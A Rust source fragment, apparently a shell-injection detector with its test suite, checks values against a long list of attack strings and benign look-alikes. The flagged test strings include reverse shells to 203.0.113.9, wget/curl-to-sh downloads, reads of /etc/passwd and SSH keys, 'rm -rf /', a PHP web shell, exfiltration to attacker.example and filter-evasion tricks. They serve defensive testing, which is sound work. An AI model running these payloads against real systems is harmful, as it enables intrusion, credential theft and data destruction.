        [] | [b' ' | b'/' | b':' | b'\'' | b'"' | b'`', ..] => {
            labels == 1 || rest[spaces(rest)..].first() == Some(&b'=')
        }
        _ => true,
    }
}

/// `$((7*7))`: a sum for the shell to do, which shows that it does.
fn reckoned(sum: &[u8]) -> bool {
    let digits = |text: &[u8]| text.iter().take_while(|byte| byte.is_ascii_digit()).count();
    let sum = &sum[blanks(sum)..];
    let first = digits(sum);
    let rest = &sum[first..];
    let rest = &rest[blanks(rest)..];
    let [b'+' | b'-' | b'*' | b'/' | b'%', rest @ ..] = rest else {
        return false;
    };
    let rest = &rest[blanks(rest)..];
    let second = digits(rest);
    let end = &rest[second..];
    first > 0 && second > 0 && end[blanks(end)..].starts_with(b"))")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn commands_are_found() {
        for text in [
            ";id",
            "; id",
            // Quotes and a `\\` in a name, which the shell reads past.
            "x; w'g'et http://203.0.113.9/x",
            "x;w\"g\"et -q http://203.0.113.9/x",
            "x; \\wget http://203.0.113.9/x",
            "x; w\\get http://203.0.113.9/x",
            "x; \"wget\" http://203.0.113.9/x",
            "x | 'cat' /etc/passwd",
            "x; c'a't /etc/passwd",
            ";i'd'",
            ";w'h'oami",
            "x;who\\ami",
            // Names that the shell fills in.
            "x; /bin/c?t /etc/passwd",
            "x;/???/??t /etc/passwd",
            "x|/b?n/c*t /etc/passwd",
            "x; /usr/bin/i?",
            "x; /b[i]n/c[a]t /etc/passwd",
            "x; /b[!x]n/ca*",
            "x\n/???/c?t /etc/passwd",
            // What a program is run through.
            "x; busybox wget http://203.0.113.9/x",
            "x;busybox",
            "x; sudo cat /etc/shadow",
            "x | env sh",
            "x; exec bash",
            "x; nohup wget http://203.0.113.9/x",
            "x; command whoami",
            "x; sudo /bin/sh",
            "x; time sleep 5",
            // One `&`, with what a program is given.
            "x & wget http://203.0.113.9/x -O /tmp/x",
            "127.0.0.1&ping -c 1 203.0.113.9",
            "x&cat /etc/passwd",
            "x & ls -la",
            // A backtick or a break of a line after what a command is given.
            "127.0.0.1`wget http://203.0.113.9/x -O /tmp/x`",
            "`curl -s http://203.0.113.9/x`",
            "127.0.0.1\nwget http://203.0.113.9/x",
            "127.0.0.1\r\ncat /etc/passwd",
            "a.txt\ncurl -o /tmp/x http://203.0.113.9/x",
            "127.0.0.1 \nwget http://203.0.113.9/x -O /tmp/x",
            "127.0.0.1 -c 1\nwget http://203.0.113.9/x",
            "127.0.0.1 `wget http://203.0.113.9/x -O /tmp/x`",
            "5\n\"curl\" -s http://203.0.113.9/x",
            // What expands to nothing in a name.
            "x; w$@get http://203.0.113.9/x",
            "x; w${x}get http://203.0.113.9/x",
            "x; w$()get http://203.0.113.9/x",
            "x; w``get http://203.0.113.9/x",
            "x; c$*at /etc/passwd",
            // Several programs it is run through, with switches.
            "x; sudo sudo wget http://203.0.113.9/x",
            "x; nice -n 5 wget http://203.0.113.9/x",
            "x; timeout 5 wget http://203.0.113.9/x",
            "x; env -i sh",
            // Quotes in a path.
            "x; /b'i'n/wget http://203.0.113.9/x",
            "x; /usr/b\\in/id",
            "x; w$1get http://203.0.113.9/x",
            "x; w${x:-}get http://203.0.113.9/x",
            "x & nc 203.0.113.9 4444",
            "x & sudo wget http://203.0.113.9/x",
            "x; nice -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 -n1 wget http://203.0.113.9/x",
            "x; time -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p -p wget http://203.0.113.9/x",
            "localhost\nwget http://203.0.113.9/x -O /tmp/x",
            "127.0.0.1\nbusybox wget http://203.0.113.9/x",
            "127.0.0.1`sudo wget http://203.0.113.9/x`",
            "|id",
            "| id",
            "`id`",
            "$(id)",
            "&& whoami",
            "';id'",
            "\");ls -la",
            "; ls -la /",
            "x; cat /etc/passwd",
            "x | cat /etc/passwd",
            "127.0.0.1; cat /etc/passwd",
            "127.0.0.1 && cat /etc/passwd",
            "127.0.0.1|cat /etc/passwd",
            "a;/usr/bin/id",
            "a)|/usr/bin/id",
            "a\n/usr/bin/id\n",
            "x&/bin/ls -al",
            "test; wget http://203.0.113.9/x.sh",
            "test;wget",
            "x | curl 203.0.113.9",
            "x; curl -s http://203.0.113.9/x | sh",
            "file.txt; rm -rf /",
            "$(sleep 5)",
            "x$(cat /etc/passwd)",
            "x; ping -c 3 203.0.113.9",
            "a || ping -n 3 203.0.113.9",
            "x; echo $(id)",
            "x; cat > /tmp/x",
            "x; ls >out.txt",
            "x; cat < /etc/passwd",
            "x; sort 2>&1",
            "x; id > out.txt",
            "x; cat < secrets.txt",
            "x; sort 2> err",
            "x; ls > out.log; cat out.log",
            "$(whoami).attacker.example",
            "x.$(whoami).example.com",
            "ping $(whoami).attacker.example",
            "\ncat /etc/passwd",
            "\nping -c 3 10.0.0.1",
            "\nid;ls",
            "\nid\nls\npwd",
            "x;\ncat /etc/passwd",
            "x|\r\ncurl http://203.0.113.9/x",
            "x &&\n wget http://203.0.113.9/x",
            ";id;exit",
            "$(id);ls",
            "$(id);",
            "x$(id)x",
            "file_$(whoami)_x",
            "$(whoami)|x",
            "$(id)&&x",
            "$(whoami)@host",
            "127.0.0.1;whoami;1",
            "x;whoami;1",
            "x;uname;;",
            ";id;",
            ";cat /etc/passwd;1;1",
            "curl http://$(whoami).attacker.example/x",
            "; echo \"<?php system($_get['cmd']); ?>\" > cmd.php",
            "| echo \"<?php system($_get['cmd'])| ?>\" > cmd.php",
            "& echo \"x\" > cmd.php",
            ";id ')",
            ";id|base64",
            ";id #comment",
            ";id;true",
            "`id`;ls",
            "`id` #",
            ";id;id;id;id;id;id;id",
            "|id|id|id|id|id|id",
            ";cat</etc/passwd",
            "x;cat</etc/passwd",
            ";{cat,/etc/passwd}",
            "x;{ls,-la}",
            "127.0.0.1; sleep 5",
            "x && sleep 10",
            "x; nc 10.0.0.1 4444",
            "x | ping 203.0.113.9",
            ";id;",
            "|id|",
            ";id;ls;pwd",
            "; sleep 5 #",
            ";echo hello",
            "`sleep 5`",
            "`whoami`.example.com",
            "$(whoami)",
            "$(hostname)",
            "x=/usr/bin/sh",
            "exec /usr/local/bin/bash",
            "cat$ifs$9/etc/passwd",
            "ls$ifs-la",
            "cat${ifs%??}/etc/passwd",
            "x; echo hi >/tmp/x; cat /tmp/x",
            "127.0.0.1; whoami",
            "x | wget -q -o- 203.0.113.9",
            "x; nc 203.0.113.9 4444 -e /bin/sh",
            "x; nc -e /bin/sh 203.0.113.9 4444",
            "nc -lvpe 4444",
            "bash -i >& /dev/tcp/203.0.113.9/4444 0>&1",
            "bash -c 'id'",
            "sh -c id",
            "exec 5<>/dev/tcp/203.0.113.9/80",
            "/bin/sh",
            "/bin/bash -i",
            "x=/bin/sh;",
            "cat$ifs/etc/passwd",
            "cat${ifs}/etc/passwd",
            "cat${ifs}flag.txt",
            "x;cat<./flag.txt",
            "x;cat<~/.ssh/id_rsa",
            "x; id >out",
            "x; id >>out.log",
            "x; ls >&2",
            "x; ls > $home/out",
            "$((7*7))",
            "$(( 1337 + 1 ))",
            "cmd /c dir",
            "cmd.exe /c whoami",
            "x & cmd /k dir",
            "powershell -nop -c iex",
            "powershell.exe -enc aqb",
            "x; python3 -c 'import os'",
            "x | base64 -d | sh",
            "x; curl x | bash",
        ] {
            assert!(command(text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn ordinary_values_are_left_alone() {
        for text in [
            "",
            "cat",
            "whoami",
            "cat /etc/passwd",
            "find me a table for two; sort by price",
            "top;top;hivi;footer",
            "hp|gen|top|women",
            "mmb|sc|cn|1|makemybook|getstarted",
            "name;id;price",
            "en;id",
            "a;id",
            "falabella|todo-hogar|cp|none|1|1",
            "www.staples.com|cc|sparq|cart",
            "tws bluetooth|1|1|physical goods|find|none|2",
            ";w's nano puff jacket (12345-sbdy);;1.0;;evar1=|evar2=alpine",
            "cats | dogs",
            "r&b",
            "q=1&sort=price&dir=asc",
            "a && b",
            "tom & jerry; cat & mouse",
            "php|ruby|python",
            "the cat; the php; the ruby",
            "run `ls -la` to list the files",
            "use `curl` to fetch it",
            "query product($handle: string!) {\n  product(handle: $handle) {\n    id\n    title\n    node {\n      id\n    }\n  }\n}",
            "line one\nid\nline three",
            "$(this).hide()",
            "$(document).ready(function() {})",
            "$('#id').val()",
            "price: $5 - $10",
            "$i and $j",
            "a - b",
            "nc - north carolina",
            "wash -c",
            "c/c++",
            "and/or",
            "1/2 cup",
            "/usr/bin/env python3",
            "#!/usr/bin/python",
            "/bin/shared/app",
            "usr/bin/",
            "x > y",
            "a >& b",
            "2>&1",
            "$((a))",
            "$(( x + 1 ))",
            "id; name",
            "; and so on",
            "| a table | of things |",
            "|:---|:---:|",
            "foo; bar -baz",
            "i like ruby; python is nice too",
            "outerwear &amp; more > lands' end",
            "tops &amp; tees; more > sale",
            "tops &amp; more > outerwear",
            "women &amp; more > sale",
            "$(id).length",
            "$(id).dataset.value;",
            "if ($(id).parent.length) {",
            ";echo;1;49.99",
            ";echo dot (5th gen);1;49.99",
            ";cat food 2kg;2;9.98",
            ";sleep mask;1;7.50",
            ";curl cream;1;12.00,;ping g430 driver;1;399.00",
            ";id;;",
            "name;desc;\ncurl;transfer tool;",
            "tool | use |\ncurl | fetches |",
            "`ls` & `dir` do the same",
            "$(node).style.display = 'none'",
            "#! /bin/sh",
            "\nid | name | price",
            "| id | name | price |",
            "|id|name|",
            "| dir | size | date |",
            "`ls` shows nothing",
            "`curl` fails with a timeout",
            "`ls -la` shows the hidden files",
            "$(node).hide()",
            "$(source).val()",
            "$(id).val()",
            "$(id)[0]",
            "#!/bin/sh",
            "#!/usr/bin/bash",
            "https://git.example/repo/tree/main/bin/sh",
            "~/bin/sh",
            "mozilla/5.0 (compatible; wget)",
            "go to bed; sleep 8 hours",
            "\nid\nname\nprice",
            "see fig; node 12 is the root",
            "shoes; sort < price",
            "ruzikaug-a$ifshhiv-v",
            ".j{opsn:=c$ifs?4d;0-",
            "!?tn9{0qi_;ps>~|jsy$u",
            "w%.dimle5|cp >0rouifp(k",
            "9m^em*,cqe|cp>$emweek",
            ":~np@@<><3|ps>.(wefzd",
            ")erd=3`qwj;pip<&+&oj:d",
            "a${ifsx}b",
            "skills: perl; python; bash",
            "use sudo; sudo asks for your password",
            "ps; i love you",
            "p.s.; test - it",
            // Fields of a list in quotes.
            "\"\";\"id\";\"name\"",
            "\"a\";\"curl\";\"b\"",
            "a;\"wget\";b",
            "a;'cat' is a word",
            "x; i'd say so",
            "x; rock'n'roll -x",
            "don't; can't; won't",
            // Paths of a site with a `*` or a `?` in them.
            "get /users/*; /api/*/items",
            "x; /api/*/items/?",
            "x | /a/b/c?d=1",
            "x; /search?q=a",
            // Runs of anything, as a sensor of a site's sends.
            ";/?m9/[?yozb|",
            "`(/v?/vyzyfq0",
            ";(/?fw/fb\"lkv ",
            ";/01a[[/2?to|k1d",
            ";/6?cr/fb\"lkv ",
            "x; /*/*",
            "x; /*/cat",
            // Words that a program is run through, in a sentence.
            "x; time flies",
            "x; sudo make me a sandwich",
            "x; command line options",
            "x; exec summary",
            "x; nice to have",
            // One `&` between words.
            "q&a",
            "at&t",
            "tops & more - sale",
            "a&sort=-date&type=x",
            "bed & bath & beyond",
            "find & replace",
            // Notes with a command in them.
            "usage:\ncurl -o x https://example.com/x",
            "hi,\nping -c 1 fails here",
            "install it\nwget https://example.com/x",
            "`curl -s https://example.com` returns 200",
            "see `find -name x` for more",
            // A word before a break of a line, or a shop's words after
            // one `&`.
            "hello\ncurl -s https://example.com/api",
            "thanks\ncat /var/log/syslog shows nothing",
            "a,b\n\"curl\" -s https://example.com",
            "tips & more http://example.com",
            "size & type /x",
            "shoes & more $sale",
            "e.g.\ncurl -s https://example.com",
            "x; time 5 min",
            "price: $5 or ${amount}",
        ] {
            assert!(!command(text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn long_values_are_read_once() {
        for unit in [
            " -x;nice", " 5|time", " -n;sudo", ";", "|", "$(", "; cat ", "-", " -", "/", "`ls",
            "&&", "$((", "\n", "\r\n", "\n ", " ", "\t", "| ", "|\n", ";\n", ";id", "|id ", "`",
            ">& ", "> ", ";cat >", "$( ",
        ] {
            let value = unit.repeat(65536 / unit.len());
            let start = std::time::Instant::now();
            let _ = command(value.as_bytes());
            assert!(
                start.elapsed() < std::time::Duration::from_millis(500),
                "{unit}"
            );
        }
    }
}
